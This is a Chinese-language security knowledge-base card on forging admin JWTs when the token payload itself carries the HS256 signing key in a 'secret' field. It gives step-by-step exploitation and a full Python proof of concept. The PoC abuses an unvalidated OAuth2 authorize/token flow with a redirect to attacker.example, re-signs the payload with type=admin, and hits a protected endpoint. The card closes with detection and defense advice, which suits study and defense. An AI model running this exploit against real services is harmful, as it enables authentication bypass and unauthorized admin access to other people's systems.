---
id: web-generic-jwt-payload-secret-claim-hs256-key-forge-admin
title: JWT 载荷自带签名密钥：token 内 secret 字段即 HS256 验签密钥，重签 type=admin 伪造管理员令牌
type: scenario
domain: web
path: web/generic/jwt
technique: jwt-payload-secret-claim-as-hmac-key-forge-admin
tags:
- web
- jwt
- oauth
- hs256
- secret-leak
- token-forgery
- auth-bypass
- privilege-escalation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T20:34:54+08:00'
  notes: 已对照原文授权码流程与两枚 JWT 复算核对：authorize/token 端点、code 与 access token 结构、payload type=user/secret/iat/exp、改 type=admin 以 secret 重签均与原文一致；成卡后复算：原文签发的 code JWT 与 access token 签名均等于以 access token payload.secret 字段值为密钥的 HMAC-SHA256（原文作者手工改 admin 的示例 token 签名与已知密钥不吻合且原文未展示其成功响应，属作者自造 token 误差，不影响密钥即 payload.secret 的结论与重签可行性）；卡内 PoC 为通用化重写，无来源 URL/文章 ID/比赛名/题目名/靶机名；domain=web 与 path 首段一致；原文未声明受影响版本，未填 affected_versions 正确；dedup 复查 duplicate 仅自身，related 均为其它密钥来源/算法混淆/不验签类非同链。
url: /docs/web/generic/jwt/web-generic-jwt-payload-secret-claim-hs256-key-forge-admin/
draft: false
kb_aliases:
- JWT payload 泄露签名密钥
- secret 字段即 JWT 密钥
- token 自带 HS256 密钥
- 自泄露 JWT 密钥重签
- OAuth2 token 篡改 type=admin
- JWT 载荷字段 密钥 伪造
---

## 一句话结论

OAuth2 授权码流程换到的访问令牌是 HS256 JWT，而它的 Payload 里带有一个 `secret` 字段——该字段的值本身就是服务端的 HMAC 签名密钥。攻击者用普通身份走完 authorize→token 拿到一枚合法 JWT，Base64 解码看到 `type: user` 与 `secret`，把 `type` 改成 `admin` 并用 `secret` 值作密钥重签同一 `iat/exp` 的 JWT，即可被 `/protected` 当管理员放行。

## 原理

- **OAuth2 授权码流程端点暴露且无客户端预注册校验**：页面 HTML 注释泄露 `POST /oauth2/authorize`、`POST /oauth2/token` 两个路由；`POST /oauth2/authorize`（form：`response_type=code&redirect_uri=<攻击者服务器>&client_id=<任意值>`）直接 302 把 `code=<JWT>` 回跳到攻击者的 redirect_uri；再 `POST /oauth2/token`（`grant_type=authorization_code&code=...&redirect_uri=<同一值>&client_id=...`）换回 `{"token_type":"Bearer","token":"<JWT>"}`。整个流程不需要已注册的客户端，也不校验用户是否同意。
- **code 与 access token 都是 JWT**：`code` 与 `token` 均为 `header.payload.signature` 三段 HS256 JWT，可直接 `base64url` 解码查看 claims。token 的 payload 形如 `{"type":"user","secret":"<S>","iat":...,"exp":...}`。
- **`secret` 字段就是 HS256 密钥**：把 payload 里的 `secret` 值当作 HMAC-SHA256 密钥对 `base64url(header).base64url(payload)` 重算签名，得到的签名与服务器签发的原始签名逐字节一致——说明服务端签发/验签用的 key 明文放在它自己签出的令牌 payload 里（自泄露）。本文成卡时对原文两枚 token 复算过：两枚签名都等于 `HMAC-SHA256(key=payload.secret)`。
- **改角色重签即提权**：服务端授权判定只读 `type` 声明（`GET /protected` 带普通 token 返回 `401 You must be admin to access this resource`）。攻击者把 `type` 改为 `admin`（保留原 `secret`、`iat`、`exp`），用同一 `secret` 重签，签名合法、字段合法，服务端视为管理员签发的令牌。

## 触发条件

- 应用以 JWT（HS256/HS384/HS512 等 HMAC 系列）作为 OAuth2 访问令牌，并在 Payload 中携带与签名密钥相同的字段（或其它可推出密钥的字段）；
- 令牌可被攻击者以其自身身份获取（正常登录、授权码流程、未公开但可调用的 token 端点均可）；
- 授权判定信任 JWT Payload 内的角色/类型声明（如 `type`、`role`），且不额外查库；
- 攻击者能离线对已知 header/payload 重算 HMAC（具备任意 JWT 库或 `hmac`/`hashlib` 即可，不需要爆破）。

## 利用步骤

1. 从页面源码/注释/JS/robots/API 文档中找到 OAuth2 端点（`/oauth2/authorize`、`/oauth2/token`）与调用方式（form 字段名、是否要求 POST）。
2. `POST /oauth2/authorize`：`response_type=code&redirect_uri=http://attacker.example/cb&client_id=任意值`，从 302 `Location: http://attacker.example/cb?code=...` 截获 `code`（本身也是 JWT）。
3. `POST /oauth2/token`：`grant_type=authorization_code&code=<上一步 code>&redirect_uri=http://attacker.example/cb&client_id=同上`，得到 `{"token_type":"Bearer","token":"<JWT>"}`。
4. Base64URL 解码 token 的三段，确认 header 为 `{"alg":"HS256","typ":"JWT"}`、payload 含 `type: user`、`secret`、`iat`、`exp`。
5. 验证 `secret` 即密钥：用 `hmac.new(payload["secret"].encode(), f"{h}.{p}".encode(), hashlib.sha256)` 计算签名并与原 signature 比对（一致则确认）。
6. 构造新 payload：`type` 改为 `admin`，其余字段（`secret`、`iat`、`exp`）保持不变；重算 Base64URL 与 HMAC 签名，拼出新 token。
7. 带 `Authorization: Bearer <新 token>` 请求 `/protected`（管理员接口），返回 200 及管理内容，完成提权。

## PoC

```python
import base64, hashlib, hmac, json, requests

B = "http://target.example"
A = "http://attacker.example/cb"

# 1) 授权码（授权端不校验 client_id/redirect_uri 注册关系）
r = requests.post(f"{B}/oauth2/authorize", data={
    "response_type": "code", "redirect_uri": A, "client_id": "any-client"},
    allow_redirects=False)
code = r.headers["Location"].split("code=")[1].split("&")[0]

# 2) 换 access token
r = requests.post(f"{B}/oauth2/token", data={
    "grant_type": "authorization_code", "code": code,
    "redirect_uri": A, "client_id": "any-client"})
token = r.json()["token"]

def b64d(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

h, p, sig = token.split(".")
payload = json.loads(b64d(p))
print(payload)                      # {"type": "user", "secret": "<S>", "iat": ..., "exp": ...}

key = payload["secret"].encode()   # payload 里的 secret 就是 HS256 密钥
# 可选自检：原签名 == HMAC(key, h + "." + p)
assert b64e(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()) == sig

payload["type"] = "admin"          # 只改角色，其余字段原样
np = b64e(json.dumps(payload, separators=(",", ":")).encode())
ns = b64e(hmac.new(key, f"{h}.{np}".encode(), hashlib.sha256).digest())
forged = f"{h}.{np}.{ns}"

r = requests.get(f"{B}/protected", headers={"Authorization": f"Bearer {forged}"})
print(r.status_code, r.text)        # 200 + 管理员数据
```

```text
# 普通 token GET /protected → 401 "You must be admin to access this resource"
# 改 payload type=admin、用 payload.secret 作 key 重签的 token → 200
```

## 变体与关联

- 关联：[[web-generic-jwt-unverified-signature-payload-tamper]]（服务端完全不验签，保留原签名即可改 `sub/role`；本卡验签是真的，但密钥从 token 自身 payload 泄露，需要重签）、[[web-generic-jwt-weak-hmac-key-bruteforce]]（密钥弱但需离线爆破；本卡密钥直接给出）、[[web-generic-jwt-alg-none-bypass]]、[[web-generic-jwt-rs256-hs256-confusion]]、[[web-generic-jwt-jwk-header-injection]]（同类算法/验签层面绕过，机制不同）。
- 关联：[[web-generic-jwt-example-config-hardcoded-secret]]、[[web-generic-jwt-go-binary-hardcoded-secret-admin-forgery]]（密钥来源换成硬编码/二进制提取）；本卡的密钥来源是令牌明文 payload 字段——凡 Payload 中出现 `secret`、`key`、`sign_key`、`hmac` 等可疑字段都要拿去做 HMAC 自检。
- 变体：HMAC 算法换成 HS384/HS512 时用对应哈希；密钥若是 base64/hex 编码存储的，先解码再作 key；`secret` 字段名也可能是其它命名（如 `k`、`salt`）。
- 变体：OAuth2 侧也可尝试授权端点无用户认证/无 client 注册校验直接领 token（本卡利用步骤第 1–3 步），或 `redirect_uri` 任意的授权码重定向（若目标是他人授权码，见 redirect_uri 相关卡）。
- 边界：若服务端用非对称算法（RS256/ES256）私钥签名、payload 无密钥字段，此卡不适用；若 payload 的 `secret` 只是业务字段而验签 key 是别的值，HMAC 自检会失败（如卡内 assert 所示），需转其它密钥来源思路。

## 检测与防御

- 防御：JWT 签名密钥只能存在于服务端配置/密钥管理服务，绝不能作为 claim 写进 token；签发前对 payload 做字段白名单，剔除任何内部/敏感字段；使用随机高熵密钥并定期轮换；改用 RS256/ES256 等非对称签名，私钥不出服务端。
- 防御：OAuth2 授权服务器必须对 `client_id` 与 `redirect_uri` 做预注册精确匹配校验、要求客户端认证（confidential client）或 PKCE，授权端点只允许已授权用户会话发起，短期一次性 code 绑定 client 与 redirect_uri。
- 检测：解码审计所有已签发 JWT 的 payload 是否含疑似密钥字段（长随机串的 `secret`/`key`）；监控 `type/role` 声明与用户实际角色不一致的管理请求、同一 `iat` 短时间内出现不同 `type` 的 token、非正常 UA/IP 使用管理员 token。
- 检测指标：响应体为 JWT 的接口检查 payload 字段；对 `alg` 为 HS 系列的令牌做密钥熵评估。
